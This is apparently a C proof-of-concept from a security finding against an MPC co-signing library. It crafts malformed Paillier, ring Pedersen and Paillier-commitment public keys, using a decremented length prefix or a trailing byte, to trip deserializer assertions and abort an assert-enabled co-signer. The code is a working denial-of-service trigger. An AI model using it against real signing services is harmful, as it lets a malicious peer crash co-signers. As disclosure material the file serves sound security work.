/* MPC-001 PoC: a malformed peer public key aborts an assert-enabled co-signer.
 *
 * Three peer-input deserializers read a length prefix from a caller-supplied
 * buffer and, on success, end with an assertion that the bytes consumed equal
 * the buffer length. A malicious peer controls the length prefix (it is part of
 * the serialized key it sends), so it can make each assertion fail:
 *
 *   paillier_public_key_deserialize            paillier.c:417     assert(len == buffer_len)
 *   ring_pedersen_public_deserialize           ring_pedersen.c:372 assert(buffer_len == len)
 *   paillier_commitment_public_key_deserialize paillier_commitment.c:539 assert(buffer_len == needed_len)
 *
 * Two trigger shapes work:
 *   (a) decrement the declared length by one (key still >= MIN_KEY_LEN_IN_BITS);
 *   (b) append a trailing byte after a valid key.
 * Either way the internal parse succeeds and the assertion fires.
 *
 * Build against an mpc-lib checkout, e.g.:
 *   gcc -I include -I <build>/src/common malformed_length_prefix_poc.c \
 *       -o poc -L <build>/src/common -lcosigner -lcrypto -lz
 *   LD_LIBRARY_PATH=<build>/src/common ./poc
 *
 * Assert-enabled build  -> SIGABRT (exit 134) at the first assertion.
 * NDEBUG build          -> every input is accepted; exit 0, no crash.
 */

#include "crypto/commitments/ring_pedersen.h"
#include "crypto/paillier/paillier.h"
#include "crypto/paillier_commitment/paillier_commitment.h"

#include <stdio.h>
#include <string.h>

static void try_paillier(void)
{
    paillier_public_key_t* pub = NULL; paillier_private_key_t* priv = NULL;
    if (paillier_generate_key_pair(1024, &pub, &priv) != PAILLIER_SUCCESS) return;
    uint8_t buf[8192]; uint32_t real = 0;
    paillier_public_key_serialize(pub, buf, sizeof(buf), &real);
    uint8_t evil[8192]; memcpy(evil, buf, real);
    evil[0] -= 1;                                  /* trigger (a) */
    printf("[paillier] real=%u, declared n_len decremented -> deserialize\n", real);
    fflush(stdout);
    paillier_public_key_t* p = paillier_public_key_deserialize(evil, real);
    printf("[paillier] survived, returned %p\n", (void*)p);
    if (p) paillier_free_public_key(p);
    paillier_free_public_key(pub); paillier_free_private_key(priv);
}

static void try_ring_pedersen(void)
{
    ring_pedersen_public_t* pub = NULL; ring_pedersen_private_t* priv = NULL;
    if (ring_pedersen_generate_key_pair(1024, &pub, &priv) != RING_PEDERSEN_SUCCESS) return;
    uint8_t buf[8192]; uint32_t real = 0;
    ring_pedersen_public_serialize(pub, buf, sizeof(buf), &real);
    uint8_t evil[8192]; memcpy(evil, buf, real);
    evil[real] = 0xAB;                             /* trigger (b) */
    printf("[ring_pedersen] real=%u, +1 trailing byte -> deserialize\n", real);
    fflush(stdout);
    ring_pedersen_public_t* p = ring_pedersen_public_deserialize(evil, real + 1);
    printf("[ring_pedersen] survived, returned %p\n", (void*)p);
    if (p) ring_pedersen_free_public(p);
    ring_pedersen_free_public(pub); ring_pedersen_free_private(priv);
}

static void try_paillier_commitment(void)
{
    paillier_commitment_private_key_t* priv = NULL;
    if (paillier_commitment_generate_private_key(1024, &priv) != PAILLIER_SUCCESS) return;
    const paillier_commitment_public_key_t* pub = paillier_commitment_private_cast_to_public(priv);
    uint8_t buf[16384]; uint32_t real = 0;
    paillier_commitment_public_key_serialize(pub, /*is_reduced=*/1, buf, sizeof(buf), &real);
    uint8_t evil[16384]; memcpy(evil, buf, real);
    evil[real] = 0xAB;                             /* trigger (b) */
    printf("[paillier_commitment] real=%u, +1 trailing byte -> deserialize\n", real);
    fflush(stdout);
    paillier_commitment_public_key_t* p = paillier_commitment_public_key_deserialize(1, evil, real + 1);
    printf("[paillier_commitment] survived, returned %p\n", (void*)p);
    if (p) paillier_commitment_free_public_key(p);
    paillier_commitment_free_private_key(priv);
}

int main(void)
{
    try_paillier();
    try_ring_pedersen();
    try_paillier_commitment();
    printf("ALL DESERIALIZERS SURVIVED (NDEBUG build)\n");
    return 0;
}
